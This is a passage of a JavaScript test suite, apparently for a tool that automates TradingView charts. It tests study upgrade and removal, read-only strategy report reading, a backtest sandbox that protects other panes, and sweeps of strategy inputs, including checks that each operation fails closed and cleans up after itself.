  assert.equal(result.removedStudyId, "old");
  assert.equal(result.newStudyId, "new1");
  assert.deepEqual(fx.log, [["create", "USER;abcdef12", "3.0"], ["inputs", ["in_0", 17]], ["remove", "old"]]);
  assert.deepEqual([...fx.studies.keys()], ["protected", "new1"]);
  assert.equal(fx.studies.get("new1").values.get("in_1"), true);
});

test("owned study removal invalidates the preview after scope, settings or action changes", async () => {
  for (const drift of ["settings", "layout", "action"]) {
    const fx = ownedStudyManagementFixture();
    const preview = await fx.run({ remove: true });
    if (drift === "settings") fx.old.values.set("in_0", 18);
    if (drift === "layout") fx.changeLayout();
    await assert.rejects(fx.run({ remove: drift !== "action", planSha256: preview.planSha256 }), /preview changed/);
    assert.deepEqual(fx.log, [], drift);
  }
  const fx = ownedStudyManagementFixture();
  const preview = await fx.run({ remove: true });
  const result = await fx.run({ remove: true, planSha256: preview.planSha256 });
  assert.equal(result.status, "complete");
  assert.deepEqual(fx.log, [["remove", "old"]]);
  assert.deepEqual([...fx.studies.keys()], ["protected"]);
});

test("owned study upgrade retains the original on failed readback and only cleans an attributable replacement", async () => {
  for (const mode of ["different-schema", "coerced", "calc-error", "unready", "wrong-version", "pane-lost", "reused-id", "replay"]) {
    const fx = ownedStudyManagementFixture(mode);
    const preview = await fx.run();
    const result = await fx.run({ planSha256: preview.planSha256 });
    assert.equal(result.status, "held", mode);
    assert.equal(fx.studies.has("old"), true, mode);
    assert.equal(fx.log.some(([event, id]) => event === "remove" && id === "old"), false, mode);
    if (["different-schema", "coerced", "calc-error", "unready"].includes(mode)) {
      assert.equal(result.newStudyState, "absent", mode);
      assert.deepEqual(fx.log.at(-1), ["remove", "new1"], mode);
    } else {
      assert.equal(fx.log.some(([event]) => event === "remove"), false, mode);
      if (mode === "pane-lost" || mode === "wrong-version") assert.ok(result.cleanupError, mode);
      if (mode !== "replay") assert.equal(result.newStudyState, "unconfirmed", mode);
    }
    if (mode === "replay") assert.deepEqual(fx.log, []);
  }
});

test("owned study upgrade preserves the verified new study if the old removal reply is lost", async () => {
  const fx = ownedStudyManagementFixture("old-reply-lost");
  const preview = await fx.run();
  const result = await fx.run({ planSha256: preview.planSha256 });
  assert.equal(result.status, "held");
  assert.match(result.error, /old removal reply lost/);
  assert.equal(result.oldStudyState, "absent");
  assert.equal(result.newStudyState, "present");
  assert.deepEqual(fx.log.at(-1), ["remove", "old"]);
  assert.deepEqual([...fx.studies.keys()], ["protected", "new1"]);
});

test("owned study upgrade does not discover a cleanup target solely from an unverified acknowledged ID", async () => {
  const fx = ownedStudyManagementFixture("unattributed-replacement");
  const preview = await fx.run();
  const result = await fx.run({ planSha256: preview.planSha256 });
  assert.equal(result.status, "held");
  assert.match(result.error, /study list changed/);
  assert.match(result.cleanupError, /replacement study identity was never verified/);
  assert.equal(result.oldStudyState, "present");
  assert.equal(result.newStudyState, "unconfirmed");
  assert.deepEqual(fx.log, [["create", "USER;abcdef12", "3.0"]]);
});

test("owned study upgrade withholds completion when removal readback reaches its deadline", async () => {
  const fx = ownedStudyManagementFixture("late-removal-readback");
  const preview = await fx.run();
  const result = await fx.run({ planSha256: preview.planSha256 });
  assert.equal(result.status, "held");
  assert.match(result.error, /removal could not be verified within 5s/);
  assert.equal(result.oldStudyState, "absent");
  assert.equal(result.newStudyState, "present");
  assert.deepEqual(fx.log.at(-1), ["remove", "old"]);
});

test("getStrategyReport is read-only and refuses stale reports", async () => {
  const cdp = fakeCdp({});
  const tv = new TradingView(cdp);
  assert.throws(() => tv.getStrategyReport({ tradesLimit: 0 }), /tradesLimit must be/);
  assert.throws(() => tv.getStrategyReport({ tradesLimit: 501 }), /tradesLimit must be/);
  assert.throws(() => tv.getStrategyReport({ tradesLimit: 2.5 }), /tradesLimit must be/);
  assert.equal(cdp.calls.length, 0);

  await tv.getStrategyReport({ tradesLimit: 10 });
  const expr = cdp.calls[0];
  assert.ok(expr.includes("activeStrategyReportData"), "must read the strategy tester data");
  // a removed strategy leaves its report behind: the gate must reject it
  assert.ok(expr.includes("act === null || act === undefined"), "stale reports must be refused");
  assert.ok(expr.includes("no strategy report available"), "missing report must fail clearly");
  assert.ok(!expr.includes("createStudy") && !expr.includes("removeEntity"), "must not touch the chart");
});

test("getStrategyReport with studyId reads only the specified pane and study", async () => {
  const cdp = fakeCdp({});
  const tv = new TradingView(cdp);
  assert.throws(() => tv.getStrategyReport({ studyId: "target" }), /requires chart_index/);
  assert.throws(() => tv.getStrategyReport({ chartIndex: 1, studyId: "target", expectedStudyId: "target" }),
    /cannot be combined/);
  assert.throws(() => tv.getStrategyReport({ chartIndex: 1, studyId: "target", requireReplayAlignment: true }),
    /cannot be combined/);
  assert.equal(cdp.calls.length, 0);

  await tv.getStrategyReport({ chartIndex: 1, studyId: "target", tradesLimit: 1 });
  const raw = {
    performance: {
      all: { netProfit: 200, profitFactor: 2, percentProfitable: 0.6, commissionPaid: 12, avgBarsInTrade: 7 },
      maxStrategyDrawDown: 40, sharpeRatio: 1.2, sortinoRatio: 1.5,
    },
  };
  const target = { id: () => "target", reportData: () => raw, metaInfo: () => ({ description: "Target" }) };
  const other = { id: () => "other", reportData: () => assert.fail("read another strategy's report") };
  const study = { isLoading: () => false };
  const replay = { isReplayStarted: () => false };
  let sources = [other, target];
  let studies = [{ id: "other" }, { id: "target" }];
  const chart = {
    symbol: () => "OANDA:EURUSD",
    resolution: () => "5",
    chartModel: () => ({ dataSources: () => sources }),
    getAllStudies: () => studies,
    getStudyById: (id) => { assert.equal(id, "target"); return study; },
  };
  const api = {
    chart: (index) => { assert.equal(index, 1); return chart; },
    activeChart: () => assert.fail("read the active pane"),
    backtestingStrategyApi: () => assert.fail("read the active report"),
    replayApi: async () => replay,
  };
  let clock = 0;
  let onTick = null;
  const run = () => {
    clock = 0;
    return vm.runInNewContext(cdp.calls.at(-1), { window: { TradingViewApi: api },
      performance: { now: () => clock },
      setTimeout: (fn, ms) => { clock += ms; onTick?.(clock); fn(); } });
  };
  const report = await run();
  assert.ok(clock >= 1000, "the report is held through a real quiet window");
  assert.deepEqual({ ...report.target }, { chartIndex: 1, studyId: "target", symbol: "OANDA:EURUSD", resolution: "5" });
  assert.equal(report.strategy, "Target");
  for (const [key, value] of Object.entries({
    netProfit: 200, profitFactor: 2, percentProfitable: 0.6, commissionPaid: 12, avgBarsInTrade: 7,
    maxDrawdown: 40, sharpeRatio: 1.2, sortinoRatio: 1.5,
  })) assert.equal(report.summary[key], value);
  assert.equal("replayAlignment" in report, false);

  // Only the selected source maps this internal property to the current input ID.
  const capital = { id: "in_34", internalID: "initial_capital", isFake: true };
  target.metaInfo = () => ({ description: "Target", inputs: [capital] });
  study.getInputValues = () => [{ id: "in_26", value: 7 }, { id: "in_34", value: 100000 }];
  assert.equal((await run()).initialCapital, 100000);
  raw.performance.initialCapital = 100001;
  await assert.rejects(run(), /initial capital/);
  delete raw.performance.initialCapital;
  onTick = now => { if (now >= 300) capital.id = "in_26"; };
  await assert.rejects(run(), /changed during the direct read/);
  onTick = null;
  target.metaInfo = () => ({ description: "Target" });

  for (const candidates of [[other], [target, { ...target }]]) {
    sources = candidates;
    await assert.rejects(run(), /strategy report source.*missing or ambiguous/);
  }
  sources = [other, target];
  studies = [{ id: "other" }];
  await assert.rejects(run(), /strategy study.*missing or ambiguous/);
  studies = [{ id: "target" }];
  study.isLoading = () => true;
  await assert.rejects(run(), /not ready/);
  study.isLoading = () => false;
  replay.isReplayStarted = () => true;
  await assert.rejects(run(), /Replay is active or unconfirmed/);
  replay.isReplayStarted = () => false;
  const replayApi = api.replayApi;
  delete api.replayApi;
  await assert.rejects(run(), /Replay is active or unconfirmed/);
  api.replayApi = replayApi;

  target.reportData = () => { sources = [other, { ...target }]; return raw; };
  await assert.rejects(run(), /changed during the direct read/);
  sources = [other, target];
  target.reportData = () => { raw.performance.all.netProfit++; return raw; };
  await assert.rejects(run(), /changed during the direct read/);

  // A recalculation that starts after the first read surfaces within the quiet window.
  target.reportData = () => raw;
  onTick = (now) => { if (now >= 300) target.reportData = () => ({ ...raw }); };
  await assert.rejects(run(), /changed during the direct read/);
  target.reportData = () => raw;
  onTick = (now) => { if (now >= 300) study.isLoading = () => true; };
  await assert.rejects(run(), /not ready/);
  study.isLoading = () => false;
  onTick = null;
  assert.equal((await run()).strategy, "Target");
});

function strategySweepFixture(mode, { live = [], existing = [], extraTexts = [], crypto = webcrypto, capital } = {}) {
  const events = [];
  const values = new Map([["pineId", "USER;abcdef12"], ["pineVersion", "6.0"], ["in_0", 5], ["in_1", true]]);
  const info = [{ id: "in_0", localizedName: "Length" }, { id: "in_1", name: "Filter" },
    { id: "pineId", name: "Pine ID" }];
  if (capital) values.set("in_26", capital.value);
  const bars = mode === "no-history" ? [] : [{ value: [10] }, { value: [20] }];
  const series = { bars: () => ({ _items: bars }) };
  let lastDeltaSize = 0;
  let staleFilter;
  let stage = 0;
  let replacedGeneration = null;
  let clock = 0;
  let added = false;
  let createdAt = null;
  let updateAt = null;
  let deferredFilter;
  let generation = 0;
  let layout = "fixed-layout";
  let sandboxPaneId = "sandbox-pane";
  let protectedValue = 1;
  let replayStarted = mode === "replay";
  let finishLateCreate;
  let raw;
  const updateReport = (filter = values.get("in_1")) => {
    raw = {
      currency: "USD",
      settings: { dateRange: { backtest: { from: 1000, to: 2000 } } },
      performance: { ...(capital ? capital.report : { initialCapital: 10000 }), all: { totalTrades: filter ? 35 : 15,
        netProfit: values.get("in_0") * 10 } },
    };
  };
  const study = {
    getInputValues: () => {
      if (mode === "late-input-failure" && clock - createdAt >= 1500 && !study.failedOnce) {
        study.failedOnce = true;
        throw new Error("late input read failed");
      }
      if (mode === "starting" && clock - createdAt < 300) return [];
      if (deferredFilter !== undefined && clock - updateAt >= 600) {
        values.set("in_1", deferredFilter);
        deferredFilter = undefined;
        if (mode === "intermediate-then-final") updateReport();
      }
      return [...values].map(([id, value]) => ({ id, value }));
    },
    getInputsInfo: () => info,
    // "double-recalc": a multi-input write recalculates twice, the second time after a 1.1 s lull (677fba4).
    isLoading: () => mode === "double-recalc"
      ? updateAt !== null && (clock - updateAt < 600 ||
        (lastDeltaSize > 1 && clock - updateAt >= 1700 && clock - updateAt < 2000))
      : updateAt !== null && mode !== "no-loading" &&
        clock - updateAt >= (mode === "early-report" ? 400 : 0) && clock - updateAt < 600,
    setInputValues: (delta) => {
      events.push(["write", delta.map(({ id, value }) => [id, value])]);
      staleFilter = values.get("in_1");
      lastDeltaSize = delta.length;
      stage = 0;
      for (const {id, value} of delta) {
        if (mode?.startsWith("intermediate") && id === "in_1") deferredFilter = value;
        else if (mode !== "wrong-input") values.set(id, value);
      }
      updateAt = clock;
      generation++;
      if (mode === "layout-change") layout = "other-layout";
      if (mode === "sandbox-protected-change") protectedValue++;
      if (mode === "sandbox-text-change") live[0].value = "z" + live[0].value.slice(1);
      if (mode === "sandbox-pane-replaced") sandboxPaneId = "another-pane";
      if (mode === "sandbox-replay-started") replayStarted = true;
      if (mode === "series-change") bars.push({ value: [30] });
      if (mode === "early-report" || mode === "no-loading") updateReport();
      if (mode === "slow-write") return Promise.resolve().then(() => { clock += 21000; });
    },
  };
  let published = 0;
  const source = {
    id: () => "temporary",
    metaInfo: () => ({ inputs: capital?.metadata ?? [] }),
    reportData: () => {
      if (mode === "late-capital" && clock - createdAt >= 1500) raw.performance.initialCapital = 123;
      if (mode === "double-recalc") {
        if (updateAt !== null && stage === 0 && clock - updateAt >= 600) {
          stage = 1;
          updateReport(staleFilter);
        } else if (updateAt !== null && stage === 1 && lastDeltaSize > 1 && clock - updateAt >= 2000) {
          stage = 2;
          updateReport();
        }
        return raw;
      }
      if (updateAt !== null && generation !== published && mode !== "stale" && mode !== "both-fail" &&
          mode !== "early-report" && mode !== "no-loading" &&
          clock - updateAt >= (mode?.startsWith("intermediate") ? 300 : 600)) {
        published = generation;
        updateReport();
      }
      // "late-replace": the accepted report is replaced once, 50 ms after the sweep could accept it.
      if (mode === "late-replace" && updateAt !== null && published === generation && replacedGeneration !== generation &&
          clock - updateAt >= 1650) {
        replacedGeneration = generation;
        updateReport();
      }
      return raw;
    },
  };
  const model = { id: () => "sandbox-model", mainSeries: () => series, dataSources: () => added ?
    [{ id: "existing", reportData: () => assert.fail("read another strategy") }, source] : [] };
  const chart = {
    _chartWidget: { id: () => sandboxPaneId },
    chartModel: () => model, symbol: () => "OANDA:EURUSD", resolution: () => "5",
    getAllStudies: () => [{ id: "existing", name: "Protected" },
      ...extraTexts.map((_, i) => ({ id: "extra" + i, name: "Extra" })),
      ...(added ? [{ id: "temporary", name: "Strategy" }] : [])],
    getStudyById: (id) => {
      if (id.startsWith("extra")) return { getInputValues: () => [{ id: "text", value: extraTexts[Number(id.slice(5))] }] };
      if (id === "existing") return { getInputValues: () => [{ id: "length", value: 20 }, ...existing] };
      assert.equal(id, "temporary");
      return study;
    },
    createStudy: async (options) => {
      events.push(["create", options.pineId, options.version]);
      if (mode?.startsWith("sandbox-create-")) {
        finishLateCreate = () => { added = true; createdAt = clock; updateReport(); };
        if (mode === "sandbox-create-rejected") throw new Error("study creation result lost");
        return mode === "sandbox-create-protected-on-other-pane" ? "live" : "existing";
      }
      added = true;
      createdAt = clock;
      if (mode === "late-create") clock += 200000;
      updateReport();
      return "temporary";
    },
    removeEntity: async (id) => {
      assert.equal(id, "temporary");
      events.push(["remove", id]);
      if (mode === "cleanup-failure" || mode === "both-fail") throw new Error("remove failed");
      added = false;
    },
  };
  const monitoringModel = { id: () => "monitoring-model" };
  const monitoring = {
    _chartWidget: { id: () => "monitoring-pane" }, chartModel: () => monitoringModel,
    symbol: () => "OANDA:AUDUSD", resolution: () => "60",
    getAllStudies: () => [{ id: "live", name: "Monitoring" }],
    getStudyById: () => ({ getInputValues: () => [{ id: "length", value: protectedValue }, ...live] }),
    removeEntity: () => assert.fail("monitoring pane must never be changed"),
  };
  const api = {
    chart: (index) => index === 1 ? chart : monitoring,
    layoutId: () => layout, layoutName: () => layout, activeChartIndex: () => 0, chartsCount: () => 2,
    replayApi: async () => ({ isReplayStarted: () => replayStarted, isAutoplayStarted: () => false,
      isJumpToBarModeEnabled: () => false, isReplayToolbarVisible: () => false }),
    studyMetaIntoRepository: () => ({ findById: async () => ({ isTVScriptStrategy: true }) }),
  };
  const tv = new TradingView({ evaluate: async (expr) => vm.runInNewContext(expr, {
    window: { TradingViewApi: api }, TextEncoder, crypto,
    performance: { now: () => clock, timeOrigin: 1000 },
    setTimeout: (fn, ms) => { clock += mode === "deadline" && updateAt !== null ? 20000 : ms; fn(); },
  }) });
  const run = async (cases, sandbox) => JSON.parse(JSON.stringify(await tv.sweepStrategyInputs({
    chartIndex: 1, pineId: "USER;abcdef12", pineVersion: "6.0", symbol: "OANDA:EURUSD", resolution: "5",
    cases, maxRuntimeSeconds: mode === "deadline" ? 15 : 120, minimumTrades: 30, sandbox,
  })));
  const capture = (protectedStudyIds = ["live", "existing"]) => tv.captureBacktestSandbox({ chartIndex: 1, protectedStudyIds });
  return { run, capture, events, info, finishLateCreate: () => finishLateCreate() };
}

test("backtest sandbox hashes long internal text on both panes without returning the source", async () => {
  const live = "a".repeat(36026), existing = "b".repeat(25278);
  const fx = strategySweepFixture(null, { live: [{ id: "text", value: live }], existing: [{ id: "text", value: existing }] });
  const original = await fx.capture();
  for (const value of [live, existing]) {
    assert.ok(original.state.includes(createHash("sha256").update(value).digest("hex")));
    assert.ok(!original.state.includes(value.slice(0, 100)));
  }
  const result = await fx.run([{ label: "test", inputs: { Length: 7 } }], original);
  assert.equal(result.status, "complete");
  assert.equal(result.chartRestored, true);
  assert.deepEqual(await fx.capture(), original);
  assert.deepEqual(fx.events.map(([kind]) => kind), ["create", "write", "remove"]);
});

test("backtest sandbox bounds text in UTF-8 bytes and retains the ordinary 256-character limit", async () => {
  const capture = (live) => strategySweepFixture(null, { live }).capture();
  const limit = "é".repeat(65536);
  const original = await capture([{ id: "text", value: limit }, { id: "in_0", value: "x".repeat(256) }]);
  assert.ok(original.state.includes(createHash("sha256").update(limit).digest("hex")));
  for (const rows of [
    [{ id: "text", value: limit + "x" }], [{ id: "text", value: "x".repeat(131073) }],
    [{ id: "in_0", value: "x".repeat(257) }], [{ id: "Text", value: "x".repeat(257) }],
    [{ id: "text", value: "a" }, { id: "text", value: "b" }],
    [{ id: "text", value: 3 }], [{ id: "text", value: "\ud800" }],
  ]) await assert.rejects(capture(rows), /sandbox/);
});

test("backtest sandbox charges repeated text per study and stops above 1 MiB before hashing", async () => {
  const extraTexts = Array(8).fill("x".repeat(128 * 1024));
  let hashes = 0;
  const crypto = { subtle: { digest: (...args) => { hashes++; return webcrypto.subtle.digest(...args); } } };
  const fx = strategySweepFixture(null, { extraTexts, crypto });
  await fx.capture();
  assert.equal(hashes, 1);
  extraTexts.push("x");
  await assert.rejects(fx.capture(), /budget exceeded/);
  extraTexts[8] = extraTexts[0];
  await assert.rejects(fx.capture(), /budget exceeded/);
  assert.equal(hashes, 1);
});

test("backtest sandbox fails closed on a failed or incomplete digest without exposing its input", async () => {
  for (const digest of [async () => { throw new Error("PRIVATE"); }, async () => new ArrayBuffer(31)]) {
    const fx = strategySweepFixture(null, { live: [{ id: "text", value: "PRIVATE" }], crypto: { subtle: { digest } } });
    await assert.rejects(fx.capture(), { message: "backtest sandbox text hash unavailable" });
    assert.deepEqual(fx.events, []);
  }
});

test("backtest sandbox rejects text changes during hashing and unavailable digests before creation", async () => {
  const live = [{ id: "text", value: "private source" }];
  const crypto = { subtle: { digest: async (...args) => {
    live[0].value = "private sourcE";
    return webcrypto.subtle.digest(...args);
  } } };
  const fx = strategySweepFixture(null, { live, crypto });
  await assert.rejects(fx.capture(), /sandbox.*changed/);
  const unavailable = strategySweepFixture(null, { live, crypto: {} });
  await assert.rejects(unavailable.capture(), /sandbox/);
  assert.deepEqual(fx.events, []);
  assert.deepEqual(unavailable.events, []);
});

test("backtest sandbox detects same-length text edits before creation and after an input write", async () => {
  const live = [{ id: "text", value: "x".repeat(36026) }];
  const fx = strategySweepFixture("sandbox-text-change", { live });
  const original = await fx.capture();
  const cases = [{ label: "default", inputs: {} }, { label: "change", inputs: { Length: 7 } }];
  live[0].value = "y".repeat(36026);
  const before = await fx.run(cases, original);
  assert.equal(before.started, false);
  assert.equal(before.status, "held");
  assert.deepEqual(fx.events, []);
  live[0].value = "x".repeat(36026);
  const after = await fx.run(cases, original);
  assert.equal(after.status, "held");
  assert.equal(after.chartRestored, false);
  assert.ok(after.results.every(row => row.report === null));
  assert.deepEqual(fx.events.map(([kind]) => kind), ["create", "write", "remove"]);
});

test("backtest sandbox verifies an unchanged monitoring pane and removes only its temporary strategy", async () => {
  const fx = strategySweepFixture();
  const original = await fx.capture();
  const result = await fx.run([{ label: "test", inputs: { Length: 7 } }], original);
  assert.equal(result.status, "complete");
  assert.equal(result.chartRestored, true);
  assert.deepEqual(await fx.capture(), original);
  assert.deepEqual(fx.events.map(([kind]) => kind), ["create", "write", "remove"]);
  await assert.rejects(fx.capture(["missing"]), /protected study is missing/);
});

test("backtest sandbox suppresses reports if protected settings, pane identity or Replay changes", async () => {
  for (const [mode, expectedRemoval] of [["sandbox-protected-change", true], ["sandbox-pane-replaced", false],
    ["sandbox-replay-started", false]]) {
    const fx = strategySweepFixture(mode);
    const original = await fx.capture();
    const result = await fx.run([{ label: "first", inputs: {} }, { label: "second", inputs: { Length: 7 } },
      { label: "third", inputs: { Length: 8 } }], original);
    assert.equal(result.status, "held", mode);
    assert.equal(result.chartRestored, false, mode);
    assert.ok(result.results.every(row => row.report === null), mode);
    assert.deepEqual(fx.events.map(([kind]) => kind), ["create", "write", ...(expectedRemoval ? ["remove"] : [])], mode);
  }
  await assert.rejects(strategySweepFixture("replay").capture(), /Replay is active/);
});

test("backtest sandbox keeps restoration unconfirmed when an attempted creation may still take effect", async () => {
  for (const [mode, explanation] of [["sandbox-create-rejected", /creation result lost/],
    ["sandbox-create-invalid-id", /did not return a new study ID/],
    ["sandbox-create-protected-on-other-pane", /did not return a new study ID/]]) {
    const fx = strategySweepFixture(mode);
    const original = await fx.capture();
    const result = await fx.run([{ label: "first", inputs: {} }, { label: "next", inputs: { Length: 7 } }], original);
    assert.equal(result.status, "held");
    assert.equal(result.studyId, null);
    assert.match(result.error, explanation);
    assert.deepEqual(await fx.capture(), original, "the late study is still absent at readback");
    assert.equal(result.chartRestored, false);
    assert.match(result.cleanupError, /creation outcome is unconfirmed/);
    assert.deepEqual(fx.events.map(([kind]) => kind), ["create"]);
    assert.ok(result.results.every(({ status, report }) => status === "skipped" && report === null));
    fx.finishLateCreate();
    assert.notEqual((await fx.capture()).state, original.state);
  }
});

const capitalMetadata = { id: "in_26", internalID: "initial_capital", isFake: true, defval: 77 };

test("sandbox and sweep use the temporary study's current initial_capital input, never its default", async () => {
  for (const report of [{}, { initialCapital: null }, { initialCapital: 100000 }]) {
    const fx = strategySweepFixture(null, { capital: { value: 100000, metadata: [capitalMetadata], report },
      existing: [{ id: "in_26", value: 123 }] });
    const out = await fx.run([{ label: "first", inputs: {} }, { label: "next", inputs: { Length: 7 } }], await fx.capture());
    assert.equal(out.status, "complete");
    assert.deepEqual(out.results.map(r => r.report.initialCapital), [100000, 100000]);
    assert.equal(out.chartRestored, true);
  }
});

test("sweep withholds unverifiable or contradictory capital before writing inputs and cleans up", async () => {
  for (const change of [
    { report: { initialCapital: 20000 } }, { report: { initialCapital: "100000" } },
    { report: { initialCapital: 0 } }, { value: 0 }, { value: -1 }, { value: Infinity }, { value: "100000" },
    { metadata: [] }, { metadata: [{ id: "in_26", name: "Initial Capital" }] },
    { metadata: [{ ...capitalMetadata, id: "in_34" }] },
    { metadata: [{ ...capitalMetadata, isFake: false }] },
    { metadata: [capitalMetadata, { ...capitalMetadata, id: "in_34" }] },
    { metadata: [capitalMetadata, { id: "in_26", name: "Other" }] },
  ]) {
    const fx = strategySweepFixture(null, { capital: { value: 100000, metadata: [capitalMetadata], ...change } });
    const out = await fx.run([{ label: "first", inputs: { Length: 7 } }, { label: "next", inputs: {} }], await fx.capture());
    assert.equal(out.status, "held", JSON.stringify(change));
    assert.match(out.error, /initial capital/);
    assert.ok(out.results.every(row => row.report === null));
    assert.equal(out.chartRestored, true);
    assert.deepEqual(fx.events.map(([kind]) => kind), ["create", "remove"]);
  }
});

test("sweep withdraws the score on late capital conflict even when the report object is unchanged", async () => {
  const fx = strategySweepFixture("late-capital", { capital: { value: 100000, metadata: [capitalMetadata] } });
  const out = await fx.run([{ label: "first", inputs: {} }], await fx.capture());
  assert.equal(out.status, "held");
  assert.equal(out.results[0].report, null);
  assert.equal(out.chartRestored, true);
  assert.match(out.error, /initial capital/);
});

test("sweep withdraws the last report when final input verification fails but cleanup succeeds", async () => {
  const fx = strategySweepFixture("late-input-failure", { capital: { value: 100000, metadata: [capitalMetadata] } });
  const out = await fx.run([{ label: "first", inputs: {} }], await fx.capture());
  assert.equal(out.chartRestored, true);
  assert.equal(out.status, "held");
  assert.match(out.error, /late input read failed/);
  assert.equal(out.results[0].status, "held");
  assert.equal(out.results[0].report, null);
});

test("strategy input sweep reuses one fixed study, applies only the delta and restores omitted inputs", async () => {
  const fx = strategySweepFixture("starting");
  const result = await fx.run([
    { label: "fast", inputs: { Length: 7, Filter: false } },
    { label: "long", inputs: { Length: 11 } },
    { label: "default", inputs: {} },
  ]);
  assert.equal(result.status, "complete");
  assert.equal(result.chartRestored, true);
  assert.equal(result.started, true);
  assert.deepEqual(result.resolvedInputs, [{ label: "Length", id: "in_0" }, { label: "Filter", id: "in_1" }]);
  assert.deepEqual(JSON.parse(JSON.stringify(fx.events)), [
    ["create", "USER;abcdef12", "6.0"],
    ["write", [["in_0", 7], ["in_1", false]]],
    ["write", [["in_0", 11], ["in_1", true]]],
    ["write", [["in_0", 5]]],
    ["remove", "temporary"],
  ]);
  assert.deepEqual(result.results.map(({status, report}) => [status, report.summary.netProfit]), [
    ["insufficient_sample", 70], ["complete", 110], ["complete", 50],
  ]);
});

test("strategy input sweep withholds unconfirmed or expired recalculations and skips later cases", async () => {
  for (const mode of ["stale", "no-loading", "early-report", "wrong-input", "deadline", "series-change"]) {
    const fx = strategySweepFixture(mode);
    const result = await fx.run([{ label: "fast", inputs: { Length: 7 } }, { label: "slow", inputs: { Length: 9 } }]);
    assert.equal(result.status, "held", mode);
    assert.equal(result.chartRestored, true, mode);
    assert.deepEqual(result.results.map(({status, report}) => [status, report]), [
      ["held", null], ["skipped", null],
    ], mode);
    assert.deepEqual(fx.events.map(([kind]) => kind), ["create", "write", "remove"], mode);
  }
  const late = strategySweepFixture("late-create");
  const result = await late.run([{ label: "fast", inputs: { Length: 7 } }]);
  assert.equal(result.status, "held");
  assert.match(result.error, /scoring deadline/);
  assert.equal(result.chartRestored, true);
  assert.deepEqual(late.events.map(([kind]) => kind), ["create", "remove"]);
});

test("strategy input sweep needs a new report after the full input set has taken effect", async () => {
  const cases = [{ label: "fast", inputs: { Length: 7, Filter: false } }, { label: "slow", inputs: { Length: 9 } }];
  const stale = strategySweepFixture("intermediate");
  const held = await stale.run(cases);
  assert.equal(held.status, "held");
  assert.deepEqual(held.results.map(({status, report}) => [status, report]), [
    ["held", null], ["skipped", null],
  ]);
  assert.deepEqual(stale.events.map(([kind]) => kind), ["create", "write", "remove"]);

  const confirmed = await strategySweepFixture("intermediate-then-final").run(cases);
  assert.equal(confirmed.status, "complete");
  assert.equal(confirmed.results[0].report.totalTrades, 15);
});

test("strategy input sweep counts input application against the recalculation deadline", async () => {
  const fx = strategySweepFixture("slow-write");
  const result = await fx.run([{ label: "fast", inputs: { Length: 7 } }, { label: "slow", inputs: { Length: 9 } }]);
  assert.equal(result.status, "held");
  assert.match(result.error, /recalculation could not be verified/);
  assert.equal(result.chartRestored, true);
  assert.deepEqual(result.results.map(({status, report}) => [status, report]), [
    ["held", null], ["skipped", null],
  ]);
  assert.deepEqual(fx.events.map(([kind]) => kind), ["create", "write", "remove"]);
});

test("strategy input sweep rejects ambiguous or hidden labels and duplicate effective settings before writing", async () => {
  for (const [cases, duplicateLabel, error] of [
    [[{ label: "one", inputs: { Length: 7 } }], true, /ambiguous/],
    [[{ label: "one", inputs: { "Pine ID": "other" } }], false, /unknown/],
    [[{ label: "one", inputs: {} }, { label: "two", inputs: { Length: 5 } }], false, /duplicate effective/],
  ]) {
    const fx = strategySweepFixture();
    if (duplicateLabel) fx.info.push({ id: "in_1", name: "Length" });
    const result = await fx.run(cases);
    assert.equal(result.status, "held");
    assert.equal(result.chartRestored, true);
    assert.match(result.error, error);
    assert.deepEqual(fx.events.map(([kind]) => kind), ["create", "remove"]);
  }
});

test("strategy input sweep keeps Replay untouched and withholds results if cleanup fails", async () => {
  const cases = [{ label: "fast", inputs: { Length: 7 } }];
  const replay = strategySweepFixture("replay");
  const blocked = await replay.run(cases);
  assert.equal(blocked.status, "held");
  assert.match(blocked.error, /Replay is active/);
  assert.deepEqual(replay.events, []);
  assert.equal(blocked.started, false);
  assert.equal(blocked.chartRestored, true);
  const cleanup = strategySweepFixture("cleanup-failure");
  const result = await cleanup.run(cases);
  assert.equal(result.status, "held");
  assert.equal(result.chartRestored, false);
  assert.match(result.cleanupError, /remove failed/);
  assert.equal(result.results[0].report, null);
  const both = await strategySweepFixture("both-fail").run(cases);
  assert.match(both.error, /recalculation could not be verified/);
  assert.match(both.cleanupError, /remove failed/);
  const moved = strategySweepFixture("layout-change");
  const stopped = await moved.run([...cases, { label: "second", inputs: {} }]);
  assert.equal(stopped.chartRestored, false);
  assert.match(stopped.error, /chart identity changed/);
  assert.match(stopped.cleanupError, /chart identity changed/);
  assert.deepEqual(moved.events.map(([kind]) => kind), ["create", "write"]);
  assert.deepEqual(stopped.results.map(({status}) => status), ["held", "skipped"]);
});

test("strategy input sweep waits out a second recalculation after a multi-input write", async () => {
  const fx = strategySweepFixture("double-recalc");
  const result = await fx.run([{ label: "both", inputs: { Length: 7, Filter: false } }]);
  assert.equal(result.status, "complete");
  assert.deepEqual([result.results[0].report.totalTrades, result.results[0].report.summary.netProfit], [15, 70],
    "the report after the second recalculation, not the intermediate one");
});

test("strategy input sweep withdraws scored cases whose report is replaced later, including the last case", async () => {
  const two = await strategySweepFixture("late-replace").run([
    { label: "first", inputs: { Length: 7 } }, { label: "second", inputs: { Length: 9 } }]);
  assert.equal(two.status, "held");
  assert.match(two.error, /changed before the next sweep case/);
  assert.deepEqual(two.results.map(({status, report}) => [status, report]), [["held", null], ["held", null]]);
  const one = await strategySweepFixture("late-replace").run([{ label: "only", inputs: { Length: 7 } }]);
  assert.equal(one.status, "held");
  assert.match(one.error, /changed after the last sweep case/);
  assert.deepEqual(one.results.map(({status, report}) => [status, report]), [["held", null]]);
  assert.equal(one.chartRestored, true);
});

test("strategy input sweep returns a not-started result for failures before the temporary strategy", async () => {
  const fx = strategySweepFixture("no-history");
  const result = await fx.run([{ label: "fast", inputs: { Length: 7 } }]);
  assert.equal(result.status, "held");
  assert.equal(result.started, false);
  assert.equal(result.chartRestored, true);
  assert.equal(result.studyId, null);
  assert.match(result.error, /chart history is unavailable/);
  assert.deepEqual(result.results, [{ label: "fast", status: "skipped", report: null }]);
  assert.deepEqual(fx.events, []);
});

test("getStrategyReport reads compact trade rows and marks the live position open", async () => {
  const cdp = fakeCdp({});
  const tv = new TradingView(cdp);
  const fx = strategyLedgerFixture();
  const asPlain = (value) => JSON.parse(JSON.stringify(value));
  await tv.getStrategyReport({ tradesLimit: 10 });
  const report = asPlain(await fx.run(cdp.calls.at(-1)));
  const side = (time, price, label) => ({ time, timeIso: new Date(time).toISOString(), price, label });
  assert.deepEqual(report.trades, [
    { number: null, direction: "long", status: "closed", entry: side(1_700_000_000_000, 100, "Long"),
